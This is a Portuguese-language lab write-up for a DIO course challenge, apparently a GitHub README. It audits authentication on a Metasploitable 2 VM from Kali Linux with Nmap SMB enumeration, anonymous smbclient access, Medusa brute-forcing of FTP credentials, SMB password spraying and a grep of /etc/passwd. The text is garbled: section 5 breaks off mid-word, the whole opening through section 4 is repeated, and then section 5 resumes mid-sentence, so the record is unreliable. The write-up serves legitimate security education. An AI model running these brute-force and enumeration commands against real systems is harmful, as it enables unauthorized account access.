# Auditoria de autenticação com Kali Linux e Medusa

Este projeto faz parte de um desafio da DIO. A ideia é montar um pequeno laboratório, conhecer algumas ferramentas de segurança e fazer testes simples em máquinas virtuais.

Os testes foram realizados entre duas máquinas no VirtualBox: Kali Linux e Metasploitable 2.

> **Atenção:** este laboratório é somente para estudo. O Metasploitable 2 possui falhas conhecidas e deve ficar em uma rede virtual isolada. Não utilize os comandos em computadores ou redes de terceiros.

## 1. Ambiente utilizado

| Item | Configuração |
|---|---|
| Virtualizador | Oracle VirtualBox 7.2.22 |
| Máquina de testes | Kali Linux 2026.3 |
| Máquina de destino | Metasploitable 2 |
| Rede | Host-Only |
| IP do Kali | `192.168.56.101` |
| IP do Metasploitable | `192.168.56.102` |

Os endereços IP foram os observados durante os testes. Eles podem mudar, então é bom conferir com `ip addr` antes de repetir os comandos.

## 2. Primeiro scan com Nmap

Comecei verificando algumas portas do Metasploitable para descobrir quais serviços estavam disponíveis.

Comando utilizado:

```bash
nmap -n -sV -p 21,22,80,445,139 192.168.56.102
```

O resultado mostrou:

| Porta | Serviço | Versão informada |
|---|---|---|
| 21 | FTP | vsftpd 2.3.4 |
| 22 | SSH | OpenSSH 4.7p1 |
| 80 | HTTP | Apache 2.2.8 |
| 139 e 445 | SMB | Samba |

O scan ajudou a escolher quais serviços seriam observados nos próximos testes.

## 3. Testes básicos com SMB

Como as portas 139 e 445 estavam abertas, fiz alguns testes para conhecer melhor o compartilhamento de arquivos do servidor.

### Verificar a versão do SMB

```bash
nmap -n -p 139,445 --script smb-protocols 192.168.56.102
```

O resultado mostrou que o servidor aceita SMBv1, uma versão antiga do protocolo.

### Ver informações do servidor

```bash
nmap -n -p 139,445 --script smb-os-discovery 192.168.56.102
```

O teste mostrou o nome `metasploitable` e identificou o Samba como versão 3.0.20-Debian.

### Listar as pastas compartilhadas

```bash
nmap -n -p 139,445 --script smb-enum-shares 192.168.56.102
```

Foram encontradas cinco pastas compartilhadas: `ADMIN$`, `IPC$`, `opt`, `print$` e `tmp`.

O resultado indicou acesso anônimo de leitura e escrita para `IPC$` e `tmp`. Para conferir a pasta `tmp`, usei:

```bash
smbclient -N //192.168.56.102/tmp -c 'ls'
```

A mensagem `Anonymous login successful` apareceu e consegui listar alguns arquivos sem informar usuário e senha. Não testei gravação ou alteração de arquivos.

## 4. Primeiro teste com Medusa no FTP

O Nmap tinha identificado o serviço FTP na porta 21. Antes do teste, conferi se a Medusa possuía o módulo FTP usando:

```bash
medusa -d
```

O módulo `ftp.mod` apareceu na lista.

Depois criei uma lista pequena, apenas para o laboratório:

```bash
printf '%s\n' '123456' 'password' 'msfadmin' > senhas-ftp.txt
```

Comando utilizado:

```bash
medusa -h 192.168.56.102 -u msfadmin -P senhas-ftp.txt -M ftp -t 1 -f -v 4
```

O resultado foi:

```text
ACCOUNT FOUND: [ftp] Host: 192.168.56.102
User: msfadmin Password: msfadmin [SUCCESS]
```

A Medusa encontrou a combinação usada no próprio laboratório: usuário `msfadmin` e senha `msfadmin`. O teste usou apenas uma conta e três senhas de exemplo.

Esse teste mostrou como uma senha simples ou padrão pode ser descoberta quando o serviço permite várias tentativas de login. A lista de senhas foi criada localmente e não foi enviada ao GitHub.

## 5. Teste de password spraying no SMB

Depois de consultar as contas locais do Metasploitable, preparei uma lista com dois usuários:

```bash
printf '%s\\n' 'msfadmin' 'user' > usuarios-smb.txt
```

Usei uma única senha para testar as contas com o módulo SMB da Medusa:

```bash
medusa -h 192.168.56.102 -U usuarios-smb.txt -p msfadmin -M smbnt -t 1 -v 4
```

O resultado informou sucesso para o usuário `msfadmin`, inclusive com acesso ao compartilhamento administrativo `ADMIN# Auditoria de autenticação com Kali Linux e Medusa

Este projeto faz parte de um desafio da DIO. A ideia é montar um pequeno laboratório, conhecer algumas ferramentas de segurança e fazer testes simples em máquinas virtuais.

Os testes foram realizados entre duas máquinas no VirtualBox: Kali Linux e Metasploitable 2.

> **Atenção:** este laboratório é somente para estudo. O Metasploitable 2 possui falhas conhecidas e deve ficar em uma rede virtual isolada. Não utilize os comandos em computadores ou redes de terceiros.

## 1. Ambiente utilizado

| Item | Configuração |
|---|---|
| Virtualizador | Oracle VirtualBox 7.2.22 |
| Máquina de testes | Kali Linux 2026.3 |
| Máquina de destino | Metasploitable 2 |
| Rede | Host-Only |
| IP do Kali | `192.168.56.101` |
| IP do Metasploitable | `192.168.56.102` |

Os endereços IP foram os observados durante os testes. Eles podem mudar, então é bom conferir com `ip addr` antes de repetir os comandos.

## 2. Primeiro scan com Nmap

Comecei verificando algumas portas do Metasploitable para descobrir quais serviços estavam disponíveis.

Comando utilizado:

```bash
nmap -n -sV -p 21,22,80,445,139 192.168.56.102
```

O resultado mostrou:

| Porta | Serviço | Versão informada |
|---|---|---|
| 21 | FTP | vsftpd 2.3.4 |
| 22 | SSH | OpenSSH 4.7p1 |
| 80 | HTTP | Apache 2.2.8 |
| 139 e 445 | SMB | Samba |

O scan ajudou a escolher quais serviços seriam observados nos próximos testes.

## 3. Testes básicos com SMB

Como as portas 139 e 445 estavam abertas, fiz alguns testes para conhecer melhor o compartilhamento de arquivos do servidor.

### Verificar a versão do SMB

```bash
nmap -n -p 139,445 --script smb-protocols 192.168.56.102
```

O resultado mostrou que o servidor aceita SMBv1, uma versão antiga do protocolo.

### Ver informações do servidor

```bash
nmap -n -p 139,445 --script smb-os-discovery 192.168.56.102
```

O teste mostrou o nome `metasploitable` e identificou o Samba como versão 3.0.20-Debian.

### Listar as pastas compartilhadas

```bash
nmap -n -p 139,445 --script smb-enum-shares 192.168.56.102
```

Foram encontradas cinco pastas compartilhadas: `ADMIN$`, `IPC$`, `opt`, `print$` e `tmp`.

O resultado indicou acesso anônimo de leitura e escrita para `IPC$` e `tmp`. Para conferir a pasta `tmp`, usei:

```bash
smbclient -N //192.168.56.102/tmp -c 'ls'
```

A mensagem `Anonymous login successful` apareceu e consegui listar alguns arquivos sem informar usuário e senha. Não testei gravação ou alteração de arquivos.

## 4. Primeiro teste com Medusa no FTP

O Nmap tinha identificado o serviço FTP na porta 21. Antes do teste, conferi se a Medusa possuía o módulo FTP usando:

```bash
medusa -d
```

O módulo `ftp.mod` apareceu na lista.

Depois criei uma lista pequena, apenas para o laboratório:

```bash
printf '%s\n' '123456' 'password' 'msfadmin' > senhas-ftp.txt
```

Comando utilizado:

```bash
medusa -h 192.168.56.102 -u msfadmin -P senhas-ftp.txt -M ftp -t 1 -f -v 4
```

O resultado foi:

```text
ACCOUNT FOUND: [ftp] Host: 192.168.56.102
User: msfadmin Password: msfadmin [SUCCESS]
```

A Medusa encontrou a combinação usada no próprio laboratório: usuário `msfadmin` e senha `msfadmin`. O teste usou apenas uma conta e três senhas de exemplo.

Esse teste mostrou como uma senha simples ou padrão pode ser descoberta quando o serviço permite várias tentativas de login. A lista de senhas foi criada localmente e não foi enviada ao GitHub.

. Não apareceu uma mensagem de sucesso para o usuário `user`, então não vou afirmar que essa conta foi autenticada.

Esse teste demonstra o password spraying: usar a mesma senha em mais de uma conta, em vez de testar várias senhas para um único usuário.

## 6. O que aprendi

- O Nmap ajuda a descobrir quais serviços estão disponíveis em uma máquina.
- O SMB pode revelar informações e pastas compartilhadas.
- Uma pasta compartilhada pode permitir acesso sem solicitar usuário e senha, dependendo de sua configuração.
- A Medusa permite testar combinações de usuário e senha em serviços como FTP e SMB.
- Senhas padrão e fáceis de adivinhar representam um risco.

Também tentei listar usuários usando outro script do Nmap:

```bash
nmap -n -p 139,445 --script smb-enum-users 192.168.56.102
```

O comando terminou, mas não retornou nomes de usuários. Portanto, essa tentativa não foi suficiente para identificar contas do servidor. Para continuar usando as ferramentas do curso, vou preparar uma lista pequena de contas locais do Metasploitable e depois utilizar o módulo SMB da Medusa.

Também consultei algumas contas cadastradas no próprio Metasploitable com:

```bash
grep -E 'msfadmin|user' /etc/passwd
```

O resultado mostrou as contas `msfadmin` e `user`. Essa consulta mostra contas locais do Linux, mas ainda não confirma que ambas possam entrar pelo SMB.

## 7. Recomendações básicas

- Trocar senhas padrão durante a instalação dos sistemas.
- Utilizar senhas fortes e diferentes para cada serviço.
- Desativar serviços que não são necessários.
- Restringir o acesso às pastas compartilhadas.
- Não permitir acesso anônimo quando não houver necessidade.
- Manter sistemas e serviços atualizados.
- Acompanhar tentativas de login que falharam.

## 8. Situação do desafio

| Atividade | Situação |
|---|---|
| Preparar Kali e Metasploitable no VirtualBox | Concluída |
| Configurar a rede Host-Only | Concluída |
| Identificar portas e serviços com Nmap | Concluída |
| Fazer testes básicos de enumeração SMB | Concluída |
| Testar autenticação FTP com Medusa | Concluída |
| Testar formulário web com DVWA | Não realizado |
| Fazer password spraying em SMB | Concluída |

O desafio permite adaptar os exercícios. Neste projeto, optei por demonstrar a preparação do laboratório, alguns testes com Nmap e SMB e um teste simples de autenticação FTP com Medusa. Não realizei o cenário de DVWA.

## Referências

- [Kali Linux](https://www.kali.org/)
- [Medusa](http://www.foofus.net/jmk/medusa/medusa.html)
- [Nmap](https://nmap.org/book/)
- [DVWA](https://github.com/digininja/DVWA)
- [GitHub Markdown](https://docs.github.com/pt/get-started/writing-on-github/getting-started-with-writing-and-formatting-on-github/basic-writing-and-formatting-syntax)
